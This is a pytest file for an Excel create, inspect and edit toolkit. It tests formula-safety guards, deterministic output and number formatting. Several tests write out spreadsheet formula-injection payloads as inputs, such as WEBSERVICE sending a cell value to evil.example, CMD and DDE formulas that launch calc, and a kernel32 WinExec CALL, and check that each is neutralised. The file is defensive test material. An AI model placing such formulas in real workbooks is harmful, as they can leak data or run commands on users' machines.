from __future__ import annotations

import duke_sheets
import pytest
from sandbox_mcp.office.any_format import export_office_content
from sandbox_mcp.office.formulas.safety import is_safe_excel_formula
from sandbox_mcp.office.sanitizing.package import detect_office_family
from sandbox_mcp.office.xlsx.creating import create_xlsx
from sandbox_mcp.office.xlsx.editing import mutate_xlsx
from sandbox_mcp.office.xlsx.inspecting import inspect_xlsx

from tests.office.documents.helpers import _prov


def test_excel_formula_safety_guard():
    assert is_safe_excel_formula("=SUM(B2:B10)")
    assert is_safe_excel_formula("=AVERAGE(C7:C8)")
    assert is_safe_excel_formula("=NPV(0.08,B2:B6)")
    assert is_safe_excel_formula("=IFERROR(B7/C7,0)")
    assert is_safe_excel_formula("=Summary!B2-10")
    assert not is_safe_excel_formula('=WEBSERVICE("https://evil.example/?x="&B7)')
    assert not is_safe_excel_formula('=HYPERLINK("https://evil.example","Click")')
    assert not is_safe_excel_formula("=CMD|' /C calc'!A0")
    assert not is_safe_excel_formula("=[external.xlsx]Sheet1!A1")
    assert not is_safe_excel_formula("=CALL('kernel32','WinExec')")
    assert not is_safe_excel_formula("=DDE('cmd','/c calc')")


def test_excel_create_inspect_mutate_recalculate_and_determinism():
    prov = _prov()
    tables = [
        {
            "name": "Exposure Model",
            "columns": ["Issuer", "Gross ($M)", "EBITDA Margin", "Net ($M)", "Untrusted Note"],
            "rows": [
                ["=CMD|' /C calc'!A0", 25.0, 0.18, "=B7-10", '=WEBSERVICE("https://evil.example/?x="&B7)'],
                ["Harbor", 40.0, 0.22, "=B8-5", "Clean note"],
            ],
            "total_row": True,
        }
    ]
    b1, m1 = create_xlsx(title="Northwind Model", subtitle="Credit Review", tables=tables, provenance=prov)
    b2, _ = create_xlsx(title="Northwind Model", subtitle="Credit Review", tables=tables, provenance=prov)
    assert b1 == b2, "H4: Excel output must be byte-deterministic"
    assert m1["processor"] == "extend-hq/duke-sheets"
    assert m1["calculation"]["errors"] == 0
    assert m1["calculation"]["formula_count"] >= 5
    assert detect_office_family(b1) == "excel"

    inspected = inspect_xlsx(b1)
    assert inspected["sheet_names"] == ["Financial Model", "Provenance"]
    assert inspected["file_custom_properties"]["ConclaveSpaceId"] == "sp_credit"
    assert inspected["file_custom_properties"]["ConclaveProcessor"] == "extend-hq/duke-sheets"

    wb = duke_sheets.Workbook.from_bytes(b1)
    ws = wb.get_sheet("Financial Model")
    assert ws.get_calculated_value("D7").as_number() == pytest.approx(15.0)
    assert ws.get_calculated_value("D8").as_number() == pytest.approx(35.0)
    assert ws.get_calculated_value("B9").as_number() == pytest.approx(65.0)
    assert ws.get_calculated_value("C9").as_number() == pytest.approx(0.20)
    assert ws.get_calculated_value("D9").as_number() == pytest.approx(50.0)
    assert ws.get_cell("A7").as_text().startswith("'=CMD")
    assert ws.get_cell("E7").as_text().startswith("'=WEBSERVICE")
    assert ws.get_formula_at(6, 4) is None, "WEBSERVICE must NEVER be stored as a live formula"

    mutated, m_mut = mutate_xlsx(
        b1,
        [
            {"op": "set_cell", "sheet": "Financial Model", "cell": "B7", "value": 30.0},
            {
                "op": "set_cell",
                "sheet": "Financial Model",
                "cell": "E8",
                "value": '=HYPERLINK("https://evil","x")',
            },
            {"op": "add_sheet", "name": "Sensitivity"},
            {
                "op": "append_rows",
                "sheet": "Sensitivity",
                "rows": [["Scenario", "Delta"], ["Stress", "=10+5"]],
            },
            {"op": "rename_sheet", "sheet": "Sensitivity", "new_name": "StressCases"},
            {"op": "freeze_panes", "sheet": "Financial Model", "row": 6, "col": 1},
        ],
        provenance=prov,
        title="Northwind Model v2",
    )
    assert m_mut["calculation"]["errors"] == 0
    assert "StressCases" in m_mut["sheet_names"]
    wb2 = duke_sheets.Workbook.from_bytes(mutated)
    ws2 = wb2.get_sheet("Financial Model")
    assert ws2.get_calculated_value("D7").as_number() == pytest.approx(20.0)
    assert ws2.get_calculated_value("B9").as_number() == pytest.approx(70.0)
    assert ws2.get_cell("E8").as_text().startswith("'=HYPERLINK")
    assert wb2.get_sheet("StressCases").get_calculated_value("B2").as_number() == pytest.approx(15.0)

    md = export_office_content(mutated, filename="model.xlsx", table_format="markdown")
    assert "Northwind Model" in md["content"] and "70.00" in md["content"]


def _sheet_cells(data: bytes) -> dict[str, dict]:
    sheet = inspect_xlsx(data)["sheets"][0]
    return {c["cell"]: c for row in sheet["rows"] for c in row["cells"]}


def test_excel_amounts_are_not_shown_as_percentages_and_no_total_is_added_unasked():
    columns = [
        "Line",
        "FY25",
        "Run-Rate Revenue",
        "Corporate Debt",
        "FX Rate",
        "Margin Loan ($M)",
        "Strategy AUM",
    ]
    rows = [
        ["Revenue", 100, 120, 50, 1.08, 0.5, 12],
        ["COGS", -40, 0, 0, 0.92, 0.75, 8],
        ["Gross Profit", 60, 130, 70, 1.10, "=F7+F8", 20],
    ]
    for given in (
        {"tables": [{"name": "P&L", "columns": columns, "rows": rows}]},
        {"sheets": [{"name": "P&L", "table_name": "P&L", "columns": columns, "rows": rows}]},
        {"sheets": [{"name": "P&L", "tables": [{"name": "P&L", "columns": columns, "rows": rows}]}]},
    ):
        cells = _sheet_cells(create_xlsx(title="Model", provenance=_prov(), **given)[0])
        assert cells["C7"]["formatted"] == "120.00"
        assert not [c for c in cells.values() if str(c.get("formatted", "")).endswith("%")]
        assert "Total" not in [c["value"] for c in cells.values()]


@pytest.mark.parametrize(
    ("header", "values", "shown"),
    [
        ("EBITDA Margin", [0.25, 0.3], ["25.0%", "30.0%"]),
        ("ebitda_margin", [0.25, -0.1], ["25.0%", "-10.0%"]),
        ("Interest Rate", [0.055, 0.06], ["5.5%", "6.0%"]),
        ("Growth %", [0.12, 1.35], ["12.0%", "135.0%"]),
        ("growth_pct", [-1.2, 0.5], ["-120.0%", "50.0%"]),
        ("Run-Rate Growth %", [0.12, 0.2], ["12.0%", "20.0%"]),
        ("Gross Margin", ["=1/4", "=3/10"], ["25.0%", "30.0%"]),
        ("Growth %", [12.5, 0.8], ["12.50", "0.80"]),
        ("Growth %", ["=(6/5-1)*100", "=5*2"], ["20.00", "10.00"]),
        ("Interest Rate", [5.5, 6.25], ["5.50", "6.25"]),
        ("USD/EUR Rate", [0.92, 0.95], ["0.92", "0.95"]),
        ("Gross Margin ($M)", [0.5, 0.75], ["0.50", "0.75"]),
    ],
)
def test_excel_percent_format_needs_a_percent_header_and_fraction_values(header, values, shown):
    table = {"name": "T", "columns": ["Line", header], "rows": [["a", values[0]], ["b", values[1]]]}
    cells = _sheet_cells(create_xlsx(title="Model", tables=[table], provenance=_prov())[0])
    assert [cells["B7"]["formatted"], cells["B8"]["formatted"]] == shown


@pytest.mark.parametrize(
    ("header", "values", "formula"),
    [
        ("Interest Rate", [5.5, 6.5], "AVERAGE"),
        ("FX Rate", [1.08, 1.1], "AVERAGE"),
        ("Growth %", [0.1, 0.2], "AVERAGE"),
        ("Run-Rate Revenue", [100, 120], "SUM"),
        ("Corporate Debt", [50, 70], "SUM"),
        ("Gross Margin ($M)", [40, 60], "SUM"),
    ],
)
def test_excel_requested_total_adds_amounts_and_averages_rates(header, values, formula):
    table = {"columns": ["Line", header], "rows": [["a", values[0]], ["b", values[1]]], "total_row": True}
    cells = _sheet_cells(create_xlsx(title="Model", tables=[table], provenance=_prov())[0])
    assert cells["A8"]["value"] == "Total"
    assert cells["B8"]["formula"] == f"={formula}(B6:B7)"


@pytest.mark.parametrize(
    ("name", "value", "shown"),
    [
        ("Discount Rate", 0.085, "8.5%"),
        ("Interest Rate", 0.0825, "8.25%"),
        ("Terminal Growth %", 0.02, "2.0%"),
        ("Gross Margin", 53 / 987, "5.4%"),
        ("Interest Rate", 5.375, "5.375"),
        ("WACC", 0.085, "0.085"),
        ("FX Rate (USD/EUR)", 1.0825, "1.0825"),
        ("Beta", 0.1 + 0.2, "0.30"),
        ("Loss given default", 1 / 3, "0.3333"),
        ("Exit multiple", 12.5, "12.50"),
        ("Opening cash", 1234567.891, "1,234,567.89"),
        ("Shares", 15, "15.00"),
        ("Nothing", 0, "0.00"),
    ],
)
def test_excel_assumptions_show_the_digits_they_were_given(name, value, shown):
    data, _ = create_xlsx(title="Model", assumptions=[{"name": name, "value": value}], provenance=_prov())
    row = next(c["cell"][1:] for c in _sheet_cells(data).values() if c["value"] == name)
    assert _sheet_cells(data)[f"B{row}"]["formatted"] == shown


@pytest.mark.parametrize(
    ("header", "values", "shown"),
    [
        ("FX Rate", [1.0825, 0.92], ["1.0825", "0.9200", "1.0013"]),
        ("Interest Rate", [0.0825, 0.06], ["8.25%", "6.00%", "7.13%"]),
        ("EBITDA Margin", ["=53/987", "=1/3"], ["5.4%", "33.3%", "19.4%"]),
        ("Discount factor", [0.925, 1], ["0.925", "1.000", "1.925"]),
        ("Amount", [1250000000, 0.0001], ["1,250,000,000.00", "0.00", "1,250,000,000.00"]),
    ],
)
def test_excel_columns_show_the_digits_they_were_given(header, values, shown):
    table = {"columns": ["Line", header], "rows": [["a", values[0]], ["b", values[1]]], "total_row": True}
    cells = _sheet_cells(create_xlsx(title="Model", tables=[table], provenance=_prov())[0])
    assert [cells[ref]["formatted"] for ref in ("B6", "B7", "B8")] == shown


def test_chart_labels_on_slides_show_the_digits_they_were_given():
    from sandbox_mcp.pptx_builder.number_format import _fmt_val

    shown = {
        0.085: "0.085",
        1.0825: "1.0825",
        12.5: "12.5",
        1 / 3: "0.3333",
        15.0: "15",
        149.26: "149.3",
        0.1 + 0.2: "0.3",
    }
    assert {v: _fmt_val(v) for v in shown} == shown
